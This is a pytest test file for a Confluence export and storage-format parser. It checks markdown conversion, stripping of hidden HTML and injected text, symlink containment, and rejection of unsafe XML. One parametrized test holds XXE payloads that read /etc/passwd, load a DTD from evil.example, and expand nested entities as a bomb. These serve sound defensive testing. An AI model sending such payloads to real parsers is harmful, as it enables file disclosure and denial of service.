from __future__ import annotations

import os
from pathlib import Path

import pytest
from bench.tools.synth.confluence import inject, injection_cases, md_to_confluence_html

from specwright.config import ProjectConfig, SourceConfig
from specwright.core.models import RunRequest
from specwright.ingest.connectors.confluence_export import ConfluenceExportConnector
from specwright.ingest.parsers.confluence import (
    UnsafeXmlError,
    parse_confluence_html,
    parse_confluence_storage,
)
from specwright.ingest.parsers.htmltree import Node, is_hidden, parse_html_tree
from specwright.ingest.parsers.registry import parse_document
from specwright.ingest.types import RawDocument
from specwright.knowledge.store import Store
from specwright.services.run_service import RunService

ROOT = Path(__file__).resolve().parents[2]
MD_DIR = ROOT / "bench/corpus/v1/files/md"


def raw(html: str, uri: str = "page.html", meta: dict[str, object] | None = None) -> RawDocument:
    return RawDocument(
        uri=uri, data=html.encode(), mime="text/html", version="sha256:x", metadata=meta or {}
    )


PAGE = """<html><head><title>SHOP : Cart rules</title>
<meta name="ajs-page-id" content="4242"><meta name="ajs-page-version" content="7">
<meta name="ajs-space-key" content="SHOP"><meta name="confluence-labels" content="cart, pricing">
<style>.x{}</style><script>alert(1)</script></head><body><div id="main-content" class="wiki-content">
<h1>Cart</h1><p>Status <span class="status-macro aui-lozenge">APPROVED</span> intro with <strong>bold</strong> and <code>code</code>.</p>
<h2>Limits</h2><ul><li>Max 10 per line<ul><li>deal items 3</li></ul></li><li>Up to 50 lines</li></ul>
<table class="confluenceTable"><tr><th>Field</th><th>Rule</th></tr><tr><td>qty</td><td>1 | 10</td></tr></table>
<div class="confluence-information-macro confluence-information-macro-warning"><div><p>Mind the limit.</p></div></div>
<div class="code panel"><div class="codeContent"><pre>POST /cart/items
{"qty": 3}</pre></div></div>
<p><img src="attachments/4242/flow.png" alt="flow"></p></div></body></html>"""


# ------------------------------------------------------------------ html tree
def test_tree_tolerates_unclosed_tags_void_elements_and_entities() -> None:
    root, comments = parse_html_tree("<p>one<p>two &amp; <br>three<!-- c --></div></p>")
    assert root.text().replace("\n", "") == "onetwo & three"
    assert comments == 1


@pytest.mark.parametrize(
    "attrs",
    [
        {"style": "display:none"},
        {"style": "DISPLAY : NONE"},
        {"style": "visibility:hidden"},
        {"style": "font-size:0px;"},
        {"style": "opacity:0;"},
        {"style": "color:#fff;"},
        {"style": "color: white"},
        {"aria-hidden": "true"},
        {"hidden": ""},
        {"class": "foo hidden"},
        {"style": "text-indent:-9999px"},
    ],
)
def test_hidden_detection(attrs: dict[str, str]) -> None:
    assert is_hidden(Node("div", attrs))


@pytest.mark.parametrize(
    "attrs", [{"style": "color:red"}, {"class": "wiki-content"}, {"style": "font-size:12px"}, {}]
)
def test_visible_elements_are_not_hidden(attrs: dict[str, str]) -> None:
    assert not is_hidden(Node("div", attrs))


# ------------------------------------------------------------------ page conversion
def test_page_metadata_ids_and_versions() -> None:
    d = parse_confluence_html(raw(PAGE))
    a = d.artifact
    assert (a.id, a.kind, a.title, a.version) == (
        "confluence:4242",
        "confluence",
        "Cart rules",
        "7",
    )
    assert a.metadata["labels"] == ["cart", "pricing"]
    assert a.metadata["space"] == "SHOP"
    assert a.content_hash == __import__("specwright.core.fingerprint", fromlist=["x"]).content_hash(
        PAGE.encode()
    )
    assert all(c.source_ref.artifact_id == "confluence:4242" for c in d.chunks)
    assert all(c.source_ref.artifact_version == "7" for c in d.chunks)


def test_conversion_keeps_structure_and_drops_scripts_and_styles() -> None:
    d = parse_confluence_html(raw(PAGE))
    assert "alert(1)" not in d.text
    assert ".x{}" not in d.text
    assert "# Cart" in d.text
    assert "## Limits" in d.text
    assert "[STATUS: APPROVED]" in d.text
    assert "**bold**" in d.text
    assert "`code`" in d.text
    assert "- Max 10 per line" in d.text
    assert "  - deal items 3" in d.text
    assert "| qty | 1 \\| 10 |" in d.text  # pipes inside cells are escaped
    assert "> **Warning:** Mind the limit." in d.text
    assert '```\nPOST /cart/items\n{"qty": 3}\n```' in d.text
    assert d.artifact.metadata["attachments"] == ["attachments/4242/flow.png"]
    assert {"status", "warning"} <= set(d.artifact.metadata["macros"])
    assert [s.id for s in d.sections] == ["cart", "cart/limits"]


def test_chunk_spans_and_tables_survive_conversion() -> None:
    d = parse_confluence_html(raw(PAGE))
    assert any(c.modality == "table" for c in d.chunks)
    for c in d.chunks:
        s, e = c.source_ref.span or (0, 0)
        assert d.text[s:e].strip("\n") == c.text


def test_title_falls_back_to_filename_and_title_prefix_is_stripped() -> None:
    d = parse_confluence_html(
        raw("<html><body><div id='main-content'><p>x</p></div></body></html>", "pages/abc.html")
    )
    assert d.artifact.title == "abc"
    assert d.artifact.id == "confluence:abc"
    d2 = parse_confluence_html(
        raw("<html><head><title>SPACE : My Page : sub</title></head><body><p>x</p></body></html>")
    )
    assert d2.artifact.title == "My Page : sub"


def test_hidden_content_is_stripped_and_reported() -> None:
    html = PAGE.replace(
        "<h2>Limits</h2>",
        '<h2>Limits</h2><div style="display:none">SECRET-1</div><!-- SECRET-2 -->',
    )
    d = parse_confluence_html(raw(html))
    assert "SECRET" not in d.text
    assert any(w.startswith("hidden_html_stripped:") for w in d.warnings)


@pytest.mark.parametrize("case", injection_cases(seed=0), ids=lambda c: c.name)
def test_every_injection_variant(case) -> None:  # type: ignore[no-untyped-def]
    base = md_to_confluence_html((MD_DIR / "cart.md").read_text(), "cart")
    d = parse_confluence_html(raw(inject(base, case), "cart.html"))
    blob = d.text + "".join(c.text for c in d.chunks)
    if case.hidden:
        assert case.canary not in blob, f"{case.name}: hidden text reached a chunk"
    else:
        assert case.canary in blob, f"{case.name}: control canary should be visible"


# ------------------------------------------------------------------ storage format / XML hardening
STORAGE = (
    '<h1>Payments</h1><p>Intro <ac:structured-macro ac:name="status"><ac:parameter ac:name="title">Draft</ac:parameter>'
    "</ac:structured-macro>.</p>"
    '<ac:structured-macro ac:name="info"><ac:rich-text-body><p>Careful here.</p></ac:rich-text-body></ac:structured-macro>'
    '<ac:structured-macro ac:name="code"><ac:plain-text-body><![CDATA[SELECT 1;]]></ac:plain-text-body></ac:structured-macro>'
    '<ac:structured-macro ac:name="expand"><ac:rich-text-body><p>Hidden detail.</p></ac:rich-text-body></ac:structured-macro>'
    '<p><ac:image><ri:attachment ri:filename="seq.png"/></ac:image></p>'
    "<table><tbody><tr><th>A</th><th>B</th></tr><tr><td>1</td><td>2</td></tr></tbody></table>"
)


def test_storage_format_macros_are_converted() -> None:
    d = parse_confluence_storage(raw(STORAGE, "p.xml"), "Payments", "99", "3")
    assert d.artifact.id == "confluence:99"
    assert "[STATUS: Draft]" in d.text
    assert "> **Info:** Careful here." in d.text
    assert "SELECT 1;" in d.text
    assert "Hidden detail." in d.text  # expand macros are content, not hidden
    assert d.artifact.metadata["attachments"] == ["seq.png"]
    assert "| 1 | 2 |" in d.text


@pytest.mark.parametrize(
    "payload",
    [
        '<!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><p>&x;</p>',
        '<!DOCTYPE lolz [<!ENTITY a "aaaaaaaaaa"><!ENTITY b "&a;&a;&a;&a;&a;&a;&a;&a;">]><p>&b;</p>',
        '<!DOCTYPE r [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]><p>x</p>',
    ],
)
def test_storage_parser_rejects_xxe_and_entity_bombs(payload: str) -> None:
    with pytest.raises(UnsafeXmlError, match="not allowed"):
        parse_confluence_storage(raw(payload, "p.xml"), "T", "1", "1")


# ------------------------------------------------------------------ connector and run service
def make_export(tmp: Path) -> Path:
    root = tmp / "export"
    (root / "attachments/4242").mkdir(parents=True)
    (root / "page.html").write_text(PAGE)
    (root / "index.html").write_text("<html><body>index</body></html>")
    (root / "attachments/4242/flow.png").write_bytes(b"\x89PNG\r\n\x1a\nfake")
    return root


def test_connector_yields_pages_and_referenced_attachments_only(tmp_path: Path) -> None:
    root = make_export(tmp_path)
    (root / "attachments/4242/unreferenced.png").write_bytes(b"\x89PNG")
    got = {d.uri: d.mime for d in ConfluenceExportConnector(root).fetch()}
    assert got == {"page.html": "text/html", "attachments/4242/flow.png": "image/png"}


def test_connector_rejects_symlinks_that_escape_the_export(tmp_path: Path) -> None:
    root = make_export(tmp_path)
    secret = tmp_path / "secret.html"
    secret.write_text("<html><body>secret</body></html>")
    os.symlink(secret, root / "leak.html")
    conn = ConfluenceExportConnector(root)
    assert "leak.html" not in {d.uri for d in conn.fetch()}
    assert any("escapes export root" in s for s in conn.skipped)


def test_run_service_ingests_a_confluence_export_and_skips_images_loudly(tmp_path: Path) -> None:
    make_export(tmp_path)
    cfg = ProjectConfig(
        project="p", sources=[SourceConfig(type="confluence_export", path="export")]
    )
    store = Store()
    r = RunService(cfg, store, base_dir=tmp_path).start(RunRequest(workflow="ingest"))
    assert r.counts == {"added": 1, "skipped": 1}  # images await the image pipeline
    assert store.artifact_ids() == ["confluence:4242"]
    assert any("no parser for .png" in s for s in r.skipped)


def test_registry_routes_html_to_the_confluence_parser() -> None:
    assert parse_document(raw(PAGE)).artifact.kind == "confluence"


def test_undefined_entities_and_malformed_xml_are_errors_not_expansions() -> None:
    from xml.etree.ElementTree import ParseError

    with pytest.raises(ParseError):
        parse_confluence_storage(raw("<p>&undefined;</p>", "p.xml"), "T", "1", "1")
    with pytest.raises(ParseError):
        parse_confluence_storage(raw("<p>unclosed", "p.xml"), "T", "1", "1")
